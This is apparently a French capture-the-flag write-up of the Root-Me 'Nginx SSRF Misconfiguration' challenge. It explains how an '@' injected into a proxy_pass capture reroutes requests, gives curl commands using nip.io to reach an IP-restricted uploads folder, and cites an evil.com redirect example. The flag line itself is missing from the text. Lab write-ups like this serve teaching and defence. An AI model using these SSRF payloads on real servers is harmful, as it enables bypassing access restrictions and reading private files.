
---

# Nginx - SSRF Misconfiguration

**Auteur** : exploit4040  
**Date** : 27 juin 2026  
**Plateforme** : Root‑Me  
**Points** : 30  
**Lien** : https://www.root-me.org/fr/Challenges/Web-Serveur/Nginx-SSRF-Misconfiguration

---

## Énoncé

Un développeur a ajouté une fonctionnalité sur son site et pense avoir correctement filtré les entrées utilisateur.  
La configuration Nginx suivante est fournie :
<img width="1612" height="706" alt="kjnk" src="https://github.com/user-attachments/assets/f477153a-0127-48b1-a2df-60d39a2b3571" />

```nginx
server {
    listen 80;
    root /var/www/app/;
    resolver 127.0.0.11 ipv6=off;

    location / {
        root /var/www/app/login/;
        try_files $uri $uri/login.html $uri/ =404;
    }

    location /static/ {
        alias /var/www/app/static/;
    }

    location /uploads/ {
        allow 127.0.0.1;
        deny all;
        autoindex on;
        alias /var/www/app/uploads/;
    }

    location ~ /dir_enum(.*) {
        proxy_pass   http://web-serveur-ch94-apache$1;
        proxy_redirect off;
    }
}
```

Le dossier `/uploads/` est protégé par une restriction IP : seul `127.0.0.1` peut y accéder.  
La `location ~ /dir_enum(.*)` capture tout ce qui suit `/dir_enum` et l’injecte directement dans l’URL de `proxy_pass`.

---

## Analyse de la vulnérabilité

La directive `proxy_pass` construit l’URL finale sous la forme :

```
http://web-serveur-ch94-apache + $1
```

Si l’on parvient à introduire un `@` dans `$1`, la partie avant le `@` est interprétée comme un **nom d’utilisateur** et la requête est redirigée vers l’hôte situé après le `@`.  
Par exemple :  
`/dir_enum@evil.com/` → `proxy_pass` appelle `http://web-serveur-ch94-apache@evil.com/`, donc l’hôte devient `evil.com`.

C’est une **SSRF (Server‑Side Request Forgery)** typique. Pour contourner la restriction du dossier `/uploads/`, il suffit de forcer le proxy à interroger `127.0.0.1`.

---

## Problème rencontré : le résolveur DNS

Un premier essai direct avec l’IP échoue :

```bash
curl --path-as-is "http://challenge01.root-me.org:59094/dir_enum@127.0.0.1/uploads/"
# → 502 Bad Gateway
```

**Explication** : le résolveur configuré (`127.0.0.11`, le DNS Docker) ne peut pas résoudre une adresse IP brute. Il attend un nom d’hôte.  
Il faut donc lui fournir un nom de domaine qui se résout en `127.0.0.1`.

---

## Solution : nip.io

Le service [nip.io](https://nip.io) effectue une résolution DNS sauvage :  
`<n'importe quoi>.<adresse IP>.nip.io` retourne l’adresse IP indiquée.  
Ainsi, `.127.0.0.1.nip.io` se résout en `127.0.0.1`.

---

## Exploitation

### 1. Lister le répertoire `/uploads/`

```bash
curl -v --path-as-is "http://challenge01.root-me.org:59094/dir_enum@.127.0.0.1.nip.io/uploads/"
<img width="973" height="280" alt="ssrfphto" src="https://github.com/user-attachments/assets/93d415d5-edae-4178-ba4a-3dd27c464cd0" />


```

Réponse (extrait) :
```html
<html>
<head><title>Index of /uploads/</title></head>
<body>
<h1>Index of /uploads/</h1><hr><pre><a href="../">../</a>
<a href="nconf.bak">nconf.bak</a>      04-Sep-2024 12:53   609
<a href="nginx.conf.bak">nginx.conf.bak</a>  04-Sep-2024 12:53   611
</pre><hr></body>
</html>
```

Deux fichiers de sauvegarde sont présents.

### 2. Lire `nconf.bak`

```bash
curl --path-as-is "http://challenge01.root-me.org:59094/dir_enum@.127.0.0.1.nip.io/uploads/nconf.bak"
<img width="1120" height="644" alt="knklnkleeeee" src="https://github.com/user-attachments/assets/d76aa3eb-d121-46a0-af69-59bf6cc2ab53" />


```

Le contenu révèle une version filtrée de la configuration, mais surtout la ligne :



🎉 **Flag obtenu !**

---

## Pourquoi le filtrage pensé par le développeur ne fonctionnait pas ?

La configuration réellement active était celle donnée dans l’énoncé, sans aucune restriction sur `$1`.  
Le développeur a probablement tenté d’ajouter un filtre (visible dans `nconf.bak`), mais le serveur tournait toujours avec la version vulnérable.

Même avec le filtre en place, l’injection du caractère `@` aurait pu être bloquée, mais le développeur avait oublié ce vecteur lors de sa correction.

---

## Conclusion

Ce challenge montre que l’utilisation de variables non échappées dans la partie hôte d’un `proxy_pass` est extrêmement dangereuse.  
Un simple `@` permet de détourner entièrement la requête et de contourner des restrictions d’accès locales.
